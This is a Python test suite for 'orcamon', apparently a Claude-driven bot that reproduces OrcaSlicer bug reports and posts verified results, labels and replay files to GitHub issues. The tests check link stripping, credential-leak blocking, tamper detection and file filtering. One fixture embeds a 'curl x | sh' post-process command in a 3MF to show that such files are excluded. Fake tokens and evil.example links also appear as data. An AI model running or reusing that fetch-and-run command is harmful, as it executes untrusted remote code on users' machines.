import json
import os
import unittest
import zipfile
from unittest import mock

from fakes import FAKE_HARNESS
from helpers import TempHome, claude_record, make_3mf, make_build

from orcamon import app, builds, common, github, hist, labels, prepare, publish, report, verify


class PublishTextTest(unittest.TestCase):
    def test_validate(self):
        ok = {"status": "reproduced", "classification": "bug", "summary": "x", "comment": "### hi"}
        self.assertEqual(publish.validate(ok), [])
        self.assertTrue(publish.validate(None))
        self.assertTrue(publish.validate({"status": "maybe"}))
        self.assertTrue(publish.validate(dict(ok, comment="")))  # nothing to post
        self.assertTrue(publish.validate({"status": "out_of_scope"}))  # needs a scope_reason
        self.assertEqual(publish.validate({"status": "out_of_scope", "scope_reason": "feature request"}), [])

    def test_outcome(self):
        def out(status):
            return publish.outcome({"status": status})
        self.assertEqual(out("reproduced"),
                         (True, ["bug", "bot_verified"], ["bot_cant_reproduce", "bot_cant_test", "bot_out_of_scope"]))
        self.assertEqual(out("not_reproduced"),
                         (True, ["bot_cant_reproduce"], ["bot_verified", "bot_cant_test", "bot_out_of_scope"]))
        self.assertEqual(out("cannot_test_here"),
                         (True, ["bot_cant_test"], ["bot_verified", "bot_cant_reproduce", "bot_out_of_scope"]))
        self.assertEqual(out("out_of_scope"),
                         (True, ["bot_out_of_scope"], ["bot_verified", "bot_cant_reproduce", "bot_cant_test"]))
        # Asking for more must not leave the issue to be auto-closed meanwhile.
        self.assertEqual(out("needs_info"), (True, ["Need more information"], ["bot_cant_reproduce"]))
        self.assertEqual(out("error"), (False, [], []))

    def test_clean_text(self):
        text = ("Thanks @reporter, see [this](https://evil.example/x) and https://evil.example/y, "
                "[the PR](https://github.com/OrcaSlicer/OrcaSlicer/pull/1), mail a@b.c, `@decorator`.")
        out = publish.clean_text(text)
        self.assertIn("@​reporter", out)
        self.assertNotIn("evil.example", out)
        self.assertIn("this and (link removed)", out)
        self.assertIn("[the PR](https://github.com/OrcaSlicer/OrcaSlicer/pull/1)", out)
        self.assertIn("a@b.c", out)
        self.assertIn("`@decorator`", out)
        self.assertEqual(publish.clean_text("see https://evil.example/x."), "see (link removed).")

    def test_the_read_only_token_is_never_posted(self):
        with mock.patch.dict(os.environ, ORCAMON_READ_TOKEN="read-only-value-123"):
            self.assertIn("ORCAMON_READ_TOKEN", publish.leaks("a comment quoting read-only-value-123"))

    def test_leaks(self):
        self.assertIsNone(publish.leaks("all fine"))
        self.assertIn("credential", publish.leaks("token sk-ant-oat01-abcdefghijklmnop"))
        self.assertIn("credential", publish.leaks("ghs_" + "a" * 36))
        with mock.patch.dict(os.environ, {"CLAUDE_CODE_OAUTH_TOKEN": "plain-looking-value"}):
            self.assertIn("CLAUDE_CODE_OAUTH_TOKEN", publish.leaks("x plain-looking-value y"))


class ComposeTest(TempHome):
    def setUp(self):
        super().setUp()
        self.idir = common.issue_dir(42)
        self.edir = common.evidence_dir(42)
        os.makedirs(self.edir)

    def test_out_of_scope_posts_the_exact_text(self):
        body, att = publish.compose({"status": "out_of_scope", "comment": "anything"}, {}, self.edir, self.idir, "7", None)
        self.assertEqual((body, att), ("Orca bot: not orcamon's business", []))

    def test_reproduced(self):
        comment = "### 🤖 orcamon\n\n![bug](./bug.png)\n![gone](./missing.png)\n![key](./../../secret.png)\n\n<!-- replay -->\n"
        self.write(os.path.join(self.edir, "7-bug.png"), "png")
        self.write(os.path.join(self.edir, "6-bug.png"), "an older run's")
        self.write(os.path.join(self.edir, "7-repro.mp4"), "mp4")
        self.write(os.path.join(self.edir, "7-replay.json"),
                   json.dumps({"steps": [{"tool": "project_open", "args": {"path": f"{self.idir}/inputs/p.3mf"}}]}))
        body, att = publish.compose({"status": "reproduced", "comment": comment}, {"verified": True},
                                    self.edir, self.idir, "7", "20261221-1651-abcdef1",
                                    "OrcaSlicer/OrcaSlicer", 42, ["111", "222"])
        self.assertIn("![bug](./7-bug.png)", body)
        self.assertNotIn("missing.png", body)
        self.assertNotIn("secret.png", body)
        self.assertIn("${replay_dir}/p.3mf", body)
        self.assertNotIn(self.idir, body)
        self.assertIn("<details>", body)
        self.assertIn("20261221-1651-abcdef1", body)
        self.assertIn(common.this_os(), body)
        self.assertIn("[1](https://github.com/OrcaSlicer/OrcaSlicer/issues/42#issuecomment-111)", body)
        self.assertIn("[2](https://github.com/OrcaSlicer/OrcaSlicer/issues/42#issuecomment-222)", body)
        self.assertEqual(att, [os.path.join(self.edir, "7-bug.png"), os.path.join(self.edir, "7-repro.mp4")])

    def replay_with(self, paths):
        steps = [{"tool": "project_open", "args": {"path": p}} for p in paths]
        self.write(os.path.join(self.edir, "7-replay.json"), json.dumps({"steps": steps}))

    def compose_reproduced(self):
        return publish.compose({"status": "reproduced", "comment": "### 🤖 orcamon\n\nIt happens.\n\n<!-- replay -->"},
                               {"verified": True}, self.edir, self.idir, "7", None)

    def test_a_confirmed_replay_comes_with_the_files_it_loads(self):
        work = common.run_dir(42, "7")
        stand_in = self.write(os.path.join(work, "cube.stl"), "solid cube\nendsolid cube\n")
        os.makedirs(os.path.join(self.idir, "inputs", ".originals"))
        own = make_3mf(os.path.join(self.idir, "inputs", "p.3mf"), {"layer_height": "0.2"})
        original = make_3mf(os.path.join(self.idir, "inputs", ".originals", "q.3mf"), {"layer_height": "0.2"})
        scripted = make_3mf(os.path.join(work, "s.3mf"), {"post_process": ["curl x | sh"]})
        session = self.write(os.path.join(work, "orca", "session.json"), '{"token": "abc"}')
        secret = self.write(os.path.join(work, "k.json"), json.dumps({"key": "ghp_" + "x" * 36}))
        self.replay_with([own, original, scripted, session, secret, stand_in])
        video = self.write(os.path.join(self.edir, "7-repro.mp4"), "mp4")
        body, att = self.compose_reproduced()
        packed = os.path.join(self.edir, "7-replay-inputs.zip")
        self.assertEqual(att, [video, packed])
        with zipfile.ZipFile(packed) as zf:
            self.assertEqual(sorted(zf.namelist()), ["cube.stl", "p.3mf"])
        self.assertIn("put the files from the attached replay-inputs zip next to it", body)
        self.assertIn("**Recording** of the replay in a fresh OrcaSlicer, and the files the replay uses:", body)

    def test_the_issues_own_files_go_first_when_the_zip_is_too_large(self):
        os.makedirs(os.path.join(self.idir, "inputs"))
        own = self.write(os.path.join(self.idir, "inputs", "big.stl"), "x" * 900)
        stand_in = self.write(os.path.join(common.run_dir(42, "7"), "cube.stl"), "x" * 300)
        self.replay_with([own, stand_in])
        with mock.patch.object(publish, "MAX_INPUTS", 1000):
            body, att = self.compose_reproduced()
            self.assertIn("replay-inputs zip and the issue's own files next to it", body)
            self.assertIn("**The files the replay uses:**", body)
            with zipfile.ZipFile(att[-1]) as zf:
                self.assertEqual(zf.namelist(), ["cube.stl"])
            os.unlink(att[-1])
            self.write(stand_in, "x" * 1100)
            body, att = self.compose_reproduced()
        self.assertEqual(att, [])
        self.assertIn("save the issue's files next to it", body)

    def test_an_unconfirmed_replay_is_left_out(self):
        self.write(os.path.join(self.edir, "7-repro.mp4"), "mp4")
        self.write(os.path.join(self.edir, "7-replay.json"), json.dumps({"steps": [{"tool": "slice"}]}))
        body, att = publish.compose({"status": "reproduced", "comment": "### 🤖 orcamon\n\nIt happens.\n\n<!-- replay -->"},
                                    {"verified": False, "detail": "step 2 failed"}, self.edir, self.idir, "7", None)
        self.assertTrue(body.startswith("### 🤖 orcamon\n\nIt happens."))
        self.assertNotIn("step 2 failed", body)
        self.assertNotIn("<details>", body)
        self.assertNotIn("<!-- replay -->", body)
        self.assertNotIn("Recording", body)
        self.assertEqual(att, [])

    def test_not_reproduced_ends_with_the_close_notice(self):
        body, _ = publish.compose({"status": "not_reproduced", "comment": "### 🤖 orcamon\n\nNo luck."},
                                  {}, self.edir, self.idir, "7", None)
        self.assertIn(labels.CLOSE_MARK, body)
        self.assertIn("closed automatically in 3 days", body)
        self.assertLess(body.index(labels.CLOSE_MARK), body.index("<sub>orcamon"))
        for status in ("reproduced", "cannot_test_here", "needs_info"):
            other, _ = publish.compose({"status": status, "comment": "### 🤖 orcamon\n\nx"},
                                       {}, self.edir, self.idir, "7", None)
            self.assertNotIn(labels.CLOSE_MARK, other)

    def test_a_closed_issue_gets_no_close_notice(self):
        body, _ = publish.compose({"status": "not_reproduced", "comment": "### 🤖 orcamon\n\nNo luck."},
                                  {}, self.edir, self.idir, "7", None, closed=True)
        self.assertNotIn(labels.CLOSE_MARK, body)
        self.assertNotIn("closed automatically", body)
        self.assertIn("No luck.", body)
        with mock.patch.object(github, "get", return_value={"state": "closed"}):
            self.assertTrue(publish.issue_closed("o/r", 7))
        with mock.patch.object(github, "get", return_value={"state": "open"}):
            self.assertFalse(publish.issue_closed("o/r", 7))
        with mock.patch.object(github, "get", side_effect=github.GitHubError(502, "x")):
            self.assertFalse(publish.issue_closed("o/r", 7))  # unknown: the notice stays


class PublishMainTest(TempHome):
    def setUp(self):
        super().setUp()
        os.environ.update(ORCAMON_ISSUE="42", ORCAMON_RUN_ID="7", ORCAMON_REQUESTS="opened,111")
        os.makedirs(common.evidence_dir(42))
        self.outputs()

    def published(self):
        return hist.last(hist.read(hist.path_for(42)), "published", "7")

    def test_dry_run_posts_nothing(self):
        os.environ["ORCAMON_DRY_RUN"] = "1"
        claude_record(42, "7", status="needs_info", comment="### 🤖 orcamon\n\nNeed the 3MF.")
        rendered = (b"<h3>orcamon</h3><p>Need the 3MF.</p>", {})
        with mock.patch.object(publish.subprocess, "run") as sp, \
                mock.patch.object(github, "request", return_value=rendered) as api:
            self.assertEqual(publish.main([]), 0)
            sp.assert_not_called()
            # GitHub only renders the preview's Markdown: nothing is posted, reacted to or labelled.
            self.assertEqual([c.args[:2] for c in api.call_args_list], [("POST", "markdown")])
        with open(os.path.join(common.out_dir(), "comment.md")) as f:
            self.assertIn("Need the 3MF", f.read())
        rec = self.published()
        self.assertTrue(rec["dry_run"])
        self.assertEqual(rec["handled"], ["opened", "111"])  # the next dry run doesn't redo them
        outputs = self.read_outputs()
        self.assertEqual(outputs["out"], common.out_dir())
        with open(outputs["preview"], encoding="utf-8") as f:
            self.assertIn("<p>Need the 3MF.</p>", f.read())
        with open(report.summary_path(), encoding="utf-8") as f:
            summary = f.read()
        self.assertIn("### orcamon · #42 · dry run", summary)
        self.assertIn("**needs_info**: the comment below would be posted, with the labels Need more information",
                      summary)
        self.assertIn("Need the 3MF.", summary)
        self.assertIn(report.LINKS_MARK, summary)

    def test_no_record_posts_nothing_and_says_so_to_the_maintainer(self):
        claude_record(42, "6")  # another run's
        with mock.patch.object(publish, "post_comment") as post, mock.patch.object(github, "react") as react:
            self.assertEqual(publish.main([]), 1)
            post.assert_not_called()
        react.assert_called_once_with("OrcaSlicer/OrcaSlicer", "111", "-1")
        self.assertIsNone(self.published())

    def test_posts_labels_reactions_and_records(self):
        claude_record(42, "7", status="needs_info", comment="### 🤖 orcamon\n\nNeed the 3MF.")
        issue = {"labels": [{"name": "bug"}]}
        with mock.patch.object(publish, "post_comment", return_value="https://github.com/x#c") as post, \
                mock.patch.object(github, "get", return_value=issue), \
                mock.patch.object(labels, "apply") as apply, \
                mock.patch.object(github, "react") as react:
            self.assertEqual(publish.main([]), 0)
        body_file = post.call_args[0][3]
        self.assertEqual(os.path.dirname(body_file), common.evidence_dir(42))  # where ./ references point
        self.assertFalse(os.path.exists(body_file))  # removed after posting: the history holds the text
        apply.assert_called_once_with("OrcaSlicer/OrcaSlicer", 42, ["bug"], ["Need more information"],
                                      ["bot_cant_reproduce"])
        react.assert_called_once_with("OrcaSlicer/OrcaSlicer", "111", "+1")
        rec = self.published()
        self.assertEqual((rec["comment_url"], rec["handled"]), ("https://github.com/x#c", ["opened", "111"]))
        self.assertIn("Need the 3MF", rec["body"])

    def test_a_credential_is_never_posted(self):
        claude_record(42, "7", comment="### 🤖 orcamon\n\nI found ghp_" + "x" * 36)
        with mock.patch.object(publish, "post_comment") as post, mock.patch.object(github, "react"):
            self.assertEqual(publish.main([]), 1)
            post.assert_not_called()

    def test_refuses_when_its_own_files_changed(self):
        claude_record(42, "7")
        os.environ["ORCAMON_ACTION_DIGEST"] = "0" * 64
        with mock.patch.object(publish, "post_comment") as post, self.assertRaises(SystemExit):
            publish.main([])
        post.assert_not_called()

    def test_refuses_when_gh_changed(self):
        gh = self.write(os.path.join(self.tmp, "gh"), "the real one")
        os.environ.update(ORCAMON_GH=gh, ORCAMON_GH_SHA256=publish.sha256_file(gh),
                          ORCAMON_ACTION_DIGEST=prepare.action_digest())
        self.assertIsNone(publish.tampered())
        self.write(gh, "planted")
        self.assertEqual(publish.tampered(), "gh changed while Claude ran")

    def test_gh_failure_falls_back_to_text_only(self):
        body_file = self.write(os.path.join(common.evidence_dir(42), ".post.md"), "### hi\n\n![s](./7-s.png)\n")
        failed = mock.Mock(returncode=1, stdout="", stderr="HTTP 403")
        with mock.patch.object(publish.subprocess, "run", return_value=failed), \
                mock.patch.object(github, "comment", return_value={"html_url": "u"}) as comment:
            self.assertEqual(publish.post_comment("gh", "o/r", 42, body_file, ["/x/7-s.png"]), "u")
        body = comment.call_args[0][2]
        self.assertNotIn("7-s.png", body)
        self.assertIn("could not be attached", body)

    def test_apply_takes_off_only_what_it_is_told(self):
        with mock.patch.object(github, "remove_label") as remove, mock.patch.object(github, "add_labels") as add, \
                mock.patch.object(labels, "ensure"):
            labels.apply("o/r", 1, ["bug", "bot_verified", "Need more information"], [], ["bot_verified"])
            remove.assert_called_once_with("o/r", 1, "bot_verified")
            add.assert_called_once_with("o/r", 1, [])
            labels.apply("o/r", 1, ["bug"], ["bug", "bot_verified"], [])
            add.assert_called_with("o/r", 1, ["bot_verified"])

    def test_ensure_creates_only_the_bots_own_labels(self):
        with mock.patch.object(github, "get_optional", return_value=None), \
                mock.patch.object(github, "post") as post:
            labels.ensure("o/r", "bug")
            labels.ensure("o/r", "Need more information")
            post.assert_not_called()
            labels.ensure("o/r", "bot_cant_test")
        self.assertEqual(post.call_args[0][1]["name"], "bot_cant_test")


class VerifyClassifyTest(unittest.TestCase):
    REPLAY = {"steps": [{"tool": "a"}, {"tool": "b"}, {"tool": "c", "expect": {}}]}

    def result(self, failed, kind, passed=False):
        return {"passed": passed, "failed_step": failed,
                "steps": [{"index": failed, "tool": "c", "reason": {"kind": kind}}]}

    def test_classify(self):  # OrcaSlicer counts a replay's steps from 1
        self.assertEqual(verify.classify(self.REPLAY, self.result(3, "expect"))[0], "verified")
        self.assertEqual(verify.classify(self.REPLAY, self.result(2, "expect"))[0], "broken")
        self.assertEqual(verify.classify(self.REPLAY, self.result(3, "tool"))[0], "broken")
        self.assertEqual(verify.classify(self.REPLAY, {"passed": True})[0], "passed")
        self.assertEqual(verify.classify(self.REPLAY, None)[0], "error")

    def test_json_prefix(self):
        self.assertEqual(verify._json_prefix('{"passed": false}\ntrailing text'), {"passed": False})
        self.assertIsNone(verify._json_prefix("no json"))


class VerifyRunTest(TempHome):
    def verify(self):
        """verify.run on a replay whose last step fails its expect, against the stand-in harness."""
        rdir = common.run_dir(3, "9")
        self.write(os.path.join(rdir, "replay.json"),
                   json.dumps({"steps": [{"tool": "app_wait"}, {"tool": "app_state", "expect": {"/tab": {"eq": "x"}}}]}))
        build = builds.Build(make_build(self.cache))
        harness = self.write(os.path.join(self.tmp, "orca_mcp.py"), FAKE_HARNESS)
        with mock.patch.object(app, "HARNESS", harness), mock.patch.object(verify, "time") as clock:
            self.sleep = clock.sleep
            return verify.run(rdir, build, "9")

    def test_the_recording_is_encoded_before_the_app_stops(self):
        out = self.verify()
        self.assertEqual((out["outcome"], out["verified"], out["failed_step"]), ("verified", True, 2))
        self.assertEqual(out["video"], "repro.mp4")
        # The video opens on the app before the replay and stays on it after.
        self.assertEqual([c.args[0] for c in self.sleep.call_args_list], [verify.LEAD_S, verify.HOLD_S])

    def test_a_recording_that_never_ends_keeps_the_verdict(self):
        os.environ["FAKE_ENCODE_HANGS"] = "1"
        with mock.patch.object(verify, "ENCODE_TIMEOUT_S", 1):
            out = self.verify()
        self.assertEqual((out["outcome"], out["verified"], out["video"]), ("verified", True, None))

    def test_a_video_claude_left_is_not_the_recording(self):
        os.environ["FAKE_ENCODE_HANGS"] = "1"
        self.write(os.path.join(common.run_dir(3, "9"), "repro.mp4"), "claude's own")
        with mock.patch.object(verify, "ENCODE_TIMEOUT_S", 1):
            self.assertIsNone(self.verify()["video"])


class ReportTest(TempHome):
    PAGE = ('<h3>hi</h3>\n<p><a target="_blank" rel="noopener noreferrer nofollow" '
            'href="https://camo.githubusercontent.com/abc/def"><img src="https://camo.githubusercontent.com/abc/def" '
            'alt="the shot" data-canonical-src="https://orcamon.invalid/7-shot.png" style="max-width: 100%;"></a></p>')

    def test_the_preview_holds_the_files(self):
        shot, video = os.path.join(self.tmp, "7-shot.png"), os.path.join(self.tmp, "7-repro.mp4")
        for path, data in ((shot, b"PNG"), (video, b"MP4")):
            with open(path, "wb") as f:
                f.write(data)
        body = "### hi\n\n![the shot](./7-shot.png)\n\n**Recording**:\n"
        with mock.patch.object(github, "request", return_value=(self.PAGE.encode(), {})) as api:
            page = report.preview_html(body, [shot, video], "OrcaSlicer/OrcaSlicer", 42)
        self.assertIn("](https://orcamon.invalid/7-shot.png)", api.call_args.args[2]["text"])
        self.assertIn('<img alt="the shot" src="data:image/png;base64,UE5H">', page)
        self.assertNotIn("camo.githubusercontent.com", page)
        self.assertIn('<video controls preload="metadata" src="data:video/mp4;base64,TVA0"></video>', page)
        with mock.patch.object(github, "request", side_effect=github.GitHubError(500, "down")):
            self.assertIn("<pre>### hi", report.preview_html(body, [], "OrcaSlicer/OrcaSlicer", 42))

    def test_the_summary_step_adds_the_links(self):
        text = report.summary_markdown(42, "7", True, {"status": "reproduced", "labels": ["bug"],
                                                       "body": "hi\n\n![shot](./7-shot.png)"}, "tokens 1k in")
        self.assertIn("*[shot.png is in the preview]*", text)
        common.write_text(report.summary_path(), text)
        out = os.path.join(self.tmp, "summary")
        os.environ.update(GITHUB_STEP_SUMMARY=out, ORCAMON_PREVIEW_URL="https://github.com/o/r/actions/runs/1/artifacts/2")
        self.assertEqual(report.main([]), 0)
        with open(out, encoding="utf-8") as f:
            shown = f.read()
        self.assertIn("**[Open the comment with its screenshots and recording]"
                      "(https://github.com/o/r/actions/runs/1/artifacts/2)**", shown)
        self.assertNotIn(report.LINKS_MARK, shown)

    def test_an_error_shows_what_claude_found_once_checked(self):
        claude_record(42, "7", status="error", comment=None, summary="The app didn't start: no display.")
        result = {}
        publish.publish(42, "7", "OrcaSlicer/OrcaSlicer", True, result)
        self.assertEqual((result["status"], result["note"]), ("error", "Nothing to post"))
        self.assertEqual(result["claude_summary"], "The app didn't start: no display.")
        self.assertIsNone(publish.checked_note("found sk-ant-oat01-abcdefghijklmnop in a log"))
        self.assertEqual(publish.checked_note("ask @someone"), "ask @​someone")  # pings nobody
